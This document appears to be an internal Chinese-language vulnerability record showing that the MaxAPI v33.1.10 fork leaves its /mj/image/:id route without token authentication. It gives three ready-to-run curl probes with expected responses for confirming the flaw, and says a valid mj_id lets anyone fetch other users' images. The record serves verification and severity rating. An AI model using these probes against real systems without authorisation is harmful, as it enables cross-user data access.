# MaxAPI v33.1.10 /mj/image/:id 未挂 TokenAuth（kb#1293 第五实例族）

> **条目关系**：kb#1293 是本漏洞的**合并版主条目**（四实例族 + 源码判据 + 定级边界），排查与处置一律以 kb#1293 为准。
> 本条只作为**第五实例族（第三方 fork MaxAPI v33.1.10）**的定点记录，与 kb#661（首例单实例）同级。
> 本条的两点独有增量：① **第三方 fork 同样未修**；② 差分口径换成 `/api/user/self`
> （回 200 + `success:false`，而不是 `/mj/task/:id/fetch` 的 401）—— 用错口径会把阳性判成阴性。

## 与 kb#1293 的关系（差异说明）
| 维度 | kb#1293 | 本条 |
|---|---|---|
| 构建 | new-api 0.4.0 / v0.9.5 / 0.7.0-rc.11 / v1.0.0-hcai | **MaxAPI v33.1.10 第三方 fork** |
| 对照端点 | `GET /mj/task/1/fetch` → 401 | **`GET /api/user/self` → 200 + `success:false`** |
| 判据绑定 | 400 业务信封 vs 401 鉴权信封 | 业务信封 vs「200 但 message 明确 invalid」**（不要绑定状态码）** |
| 落地 | 未取到 mj_id（structural） | 同（未枚举到 mj_id）→ medium |

## 前置条件
- 目标 `:3000`（或 443 同源）可达，MaxAPI v33.1.10 / New API / one-api 系构建。
- 零凭据：无需 Cookie / Authorization / API key。
- **必须 `curl --noproxy '*'` 直连**：走本机/平台代理会 000 / TLS EOF / 响应被改写 = 假阴性第一名。

## 三发差分（照抄可复现）

### ① 匿名进入 handler（主判据）
```bash
T=http://<host>:3000
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -m 15 -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$T/mj/image/0741798445574458"
# → 400 / 37B
# {"error":"midjourney_task_not_found"}
```
业务信封而非 401 ⇒ 请求已越过鉴权进入 controller 并按 `mj_id` 查库。

### ② 伪造 Bearer 不改变结果（排除「已挂 TokenAuth 但宽松放行」）
```bash
curl -sS --noproxy '*' -m 15 -A "$UA" \
  -H 'Authorization: Bearer sk-rcprobe000000000000000000000000000000000000000000' \
  -w '\n[%{http_code} %{size_download}B]\n' "$T/mj/image/0741798445574458"
# → 400 / 37B，与 ① 逐字节完全一致
```

### ③ 决定性对照：同一枚假 token 在 TokenAuth 保护下被判无效
```bash
curl -sS --noproxy '*' -m 15 -A "$UA" \
  -H 'Authorization: Bearer sk-rcprobe000000000000000000000000000000000000000000' \
  -w '\n[%{http_code} %{size_download}B]\n' "$T/api/user/self"
# → 200 / 108B
# {"message":"You are not authorized to perform this operation. The access token is invalid.","success":false}
```

**判读**：同 token 在 ③ 被明确拒绝、在 ② 被完全忽略 ⇒ 鉴权中间件本身有效，
缺失点精确落在 `/mj/image/:id`（不是全站无鉴权）。

## 判据速查
| 现象 | 结论 |
|---|---|
| 400 + `{"error":"midjourney_task_not_found"}`（37B），匿名与伪造 Bearer 均如此 | 未认证越过 TokenAuth，缺陷成立 |
| 同 token 打 `/api/user/self` → 200 + `success:false` + "access token is invalid" | 鉴权层有效，缺失点仅在该路由 |
| 同 token 打 `/api/user/self` → 401 | 也是鉴权生效；不同 fork 形态不同，**不要把 200 当失败** |
| `/mj/image/:id` 回 401 | 已修复，本条不成立 |

## 影响与边界（诚实）
- 任意外部访问者无需账号即可**试探 MJ 任务 ID 并读取对应图片中继**（handler 服务端 GET `midjourneyTask.ImageUrl` 后 io.Copy 透传，按 `mj_id` 全局查询**无 user_id 归属校验** ⇒ 跨用户数据面）。
- 本次**未枚举到有效 mj_id**，只证明鉴权缺失这一层，故定 **medium**；一旦持有有效 mj_id（Discord snowflake 18-19 位数字串，MJ 通道启用时可自然产出）即可直接取图，应升 high。
- 整数任务 id 不适用：整数 id 走带归属校验的 `GetByMJId(userId, mjId)`，与本路径无关。

## 失败常见原因
1. **走代理** → 000 / TLS EOF / 响应改写（本族最高频假阴性）。
2. 目标已修 → ① 变 401，与 ③ 同形 ⇒ 直接判死。
3. 用 `/mj/task/:id/fetch` 的 401 口径找对照，在只提供 `/api/user/self` 的 fork 上找不到 → 误判「无对照」。本族的对照是 **200 + success:false**。
4. 打到 443 上的反向代理但后端不同实例 → 换 `--resolve` 钉源站或直连 `:3000`。
5. 200 + 大段 HTML（SPA 回落）→ 该路径未按 GET 注册 / 被前端路由接管。